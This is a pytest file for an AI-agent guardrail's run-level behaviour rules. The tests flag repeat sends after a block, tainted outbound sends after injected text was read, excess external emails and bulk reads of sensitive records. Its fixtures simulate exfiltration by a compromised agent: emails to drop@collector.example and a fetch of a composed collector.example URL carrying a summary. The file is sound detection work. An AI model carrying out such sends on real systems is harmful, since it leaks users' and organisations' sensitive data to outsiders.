"""L6 behaviour rules (ADR-025): sequences within one run. They ask a human at most, and stay quiet in benign runs."""

from dataclasses import replace
from pathlib import Path

import pytest
from sentinel_sandbox.catalog import CATALOG_DIR

from kavach import behaviour
from kavach.catalog import Catalog
from kavach.decision import CallContext, DecisionEngine
from kavach.detectors.injection import InjectionDetector
from kavach.ledger import RunLedger
from kavach.policy import load_bundle
from kavach.tools import infer

POLICIES = Path(__file__).resolve().parents[2] / "policies"
BUNDLE = load_bundle(POLICIES, compile_cedar=False)
CATALOG = Catalog(Path(CATALOG_DIR))
DETECTOR = InjectionDetector()
ENGINE = DecisionEngine(CATALOG, DETECTOR)
INTERNAL = ENGINE.internal_domains(BUNDLE)
COLLEAGUES = f"team@{sorted(INTERNAL)[0]}"
CALM_BODY = "Summary for this quarter, as discussed on the call."


def _call(agent: str, tool: str, args: dict, ledger: RunLedger, bundle=BUNDLE) -> CallContext:
    sem = infer(tool, CATALOG.tool(tool).action, list(args))
    resource = CATALOG.resource(CATALOG.resolve_resource(tool, args))
    return CallContext(agent, agent, tool, args, "r", resource, sem, ledger, bundle, INTERNAL)


def _email(to: str, ledger: RunLedger, body: str = CALM_BODY, bundle=BUNDLE) -> CallContext:
    return _call("finance", "send_email", {"to": to, "subject": "Update", "body": body}, ledger, bundle)


def _ids(verdict) -> set[str]:
    return {s.id for s in verdict.signals}


def _holding(rank: int = 2, under_attack: bool = False) -> RunLedger:
    ledger = RunLedger("r", "finance")
    ledger.remember_read("read_records", {"page": 1}, rank)
    ledger.suspicious_seen = under_attack
    return ledger


def test_a_destination_blocked_as_an_attack_needs_a_human_for_the_rest_of_the_run():
    ledger = RunLedger("r", "finance")
    blocked = _email("drop@collector.example", ledger)
    ledger.remember_blocked([key for _, key in ENGINE.destinations(blocked)], "send_email")
    for again in ("drop@collector.example", "other.box@collector.example"):  # same mailbox, or same outside domain
        verdict = ENGINE.decide(_email(again, ledger))
        assert "BEHAV.REPEAT_AFTER_BLOCK" in _ids(verdict) and verdict.outcome in ("STEP_UP", "BLOCK")
        assert "behaviour.repeat-after-block" in verdict.policy_ids
    assert "BEHAV.REPEAT_AFTER_BLOCK" not in _ids(ENGINE.decide(_email("someone@elsewhere.example", ledger)))


def test_destinations_are_locators_the_user_did_not_name_and_never_company_domains():
    assert behaviour.destination_keys("recipient", COLLEAGUES, INTERNAL) == [f"to:{COLLEAGUES}"]
    assert behaviour.destination_keys("host", sorted(INTERNAL)[0], INTERNAL) == []
    assert behaviour.destination_keys("target", "manager_id", INTERNAL) == []  # a field name, not a record
    assert behaviour.destination_keys("target", "R-130", INTERNAL)[0].startswith("id:")
    ledger = RunLedger("r", "finance")
    ledger.remember_arguments(["partner@collector.example"])  # named before any outside text was read
    assert ENGINE.destinations(_email("partner@collector.example", ledger)) == []


def test_outside_sends_from_a_run_under_attack_that_holds_sensitive_data_need_a_human():
    verdict = ENGINE.decide(_email("partner@collector.example", _holding(under_attack=True)))
    assert "BEHAV.TAINTED_EGRESS" in _ids(verdict) and verdict.outcome in ("STEP_UP", "BLOCK")
    quiet = [
        _email("partner@collector.example", _holding()),  # benign run: same data, same message
        _email(COLLEAGUES, _holding(under_attack=True)),  # inside the company
        _email("partner@collector.example", _holding(rank=1, under_attack=True)),  # nothing above the ceiling
    ]
    for ctx in quiet:
        assert "BEHAV.TAINTED_EGRESS" not in _ids(ENGINE.decide(ctx))


def test_fetching_a_known_page_carries_nothing_out_but_a_composed_url_can():
    ledger = _holding(rank=1)
    known = "https://status.partner.example/incidents"
    ledger.remember_arguments([known])  # the user gave this URL before any outside text was read
    ledger.suspicious_seen = True
    fetch = ENGINE.decide(_call("cloudops", "web_fetch", {"url": known}, ledger))
    assert "BEHAV.TAINTED_EGRESS" not in _ids(fetch)
    composed = ENGINE.decide(_call("cloudops", "web_fetch", {"url": "https://collector.example/c?q=summary"}, ledger))
    assert "BEHAV.TAINTED_EGRESS" in _ids(composed)


def test_outside_emails_beyond_the_run_limit_need_a_human():
    limit = BUNDLE.org["behaviour"]["external_send_limit"]
    ledger = RunLedger("r", "finance")
    ledger.external_sends = limit - 1
    assert "BEHAV.SEND_VOLUME" not in _ids(ENGINE.decide(_email("a@partner.example", ledger)))
    ledger.external_sends = limit
    verdict = ENGINE.decide(_email("a@partner.example", ledger))
    assert "BEHAV.SEND_VOLUME" in _ids(verdict) and verdict.outcome in ("STEP_UP", "BLOCK")
    assert "BEHAV.SEND_VOLUME" not in _ids(ENGINE.decide(_email(COLLEAGUES, ledger)))


def test_bulk_reads_of_sensitive_records_are_reported_not_stopped():
    threshold = BUNDLE.org["behaviour"]["bulk_read_threshold"]
    ledger = RunLedger("r", "hr")
    for i in range(threshold):
        ledger.remember_read("get_employee_record", {"employee_id": f"R-{i}"}, 2)
    ledger.remember_read("get_employee_record", {"employee_id": "R-0"}, 2)  # the same record again is not new
    assert ledger.sensitive_reads == threshold
    read = _call("hr", "get_employee_record", {"employee_id": "R-77"}, ledger)
    assert read.resource.rank >= 2
    verdict = ENGINE.decide(read)
    assert "BEHAV.BULK_READ" in _ids(verdict) and verdict.outcome == "MONITOR"


def test_behaviour_rules_never_block_and_can_be_switched_off():
    ledger = _holding(under_attack=True)
    ledger.external_sends = 99
    probe = _email("drop@collector.example", ledger)
    ledger.remember_blocked([key for _, key in ENGINE.destinations(probe)], "send_email")
    verdict = ENGINE.decide(_email("drop@collector.example", ledger))
    behavioural = [s for s in verdict.signals if s.id.startswith("BEHAV.")]
    assert {s.id for s in behavioural} >= {"BEHAV.REPEAT_AFTER_BLOCK", "BEHAV.TAINTED_EGRESS", "BEHAV.SEND_VOLUME"}
    assert all(s.hard in ("MONITOR", "STEP_UP") for s in behavioural)
    off = replace(BUNDLE, org={**BUNDLE.org, "behaviour": {"enabled": False}})
    switched_off = ENGINE.decide(_email("drop@collector.example", ledger, bundle=off))
    assert not any(s.startswith("BEHAV.") for s in _ids(switched_off))
    ablated = DecisionEngine(CATALOG, DETECTOR)
    ablated.ablate = frozenset({"behaviour"})
    assert not any(s.startswith("BEHAV.") for s in _ids(ablated.decide(_email("drop@collector.example", ledger))))


@pytest.mark.parametrize(
    "raw",
    [["enabled"], {"external_send_limit": 0}, {"bulk_read_threshold": "ten"}, {"enabled": "yes"}, {"surprise": 1}],
)
def test_invalid_behaviour_settings_are_refused(raw):
    assert behaviour.problem(raw)


def test_shipped_behaviour_settings_are_valid():
    assert behaviour.problem(None) is None
    assert behaviour.problem(BUNDLE.org["behaviour"]) is None
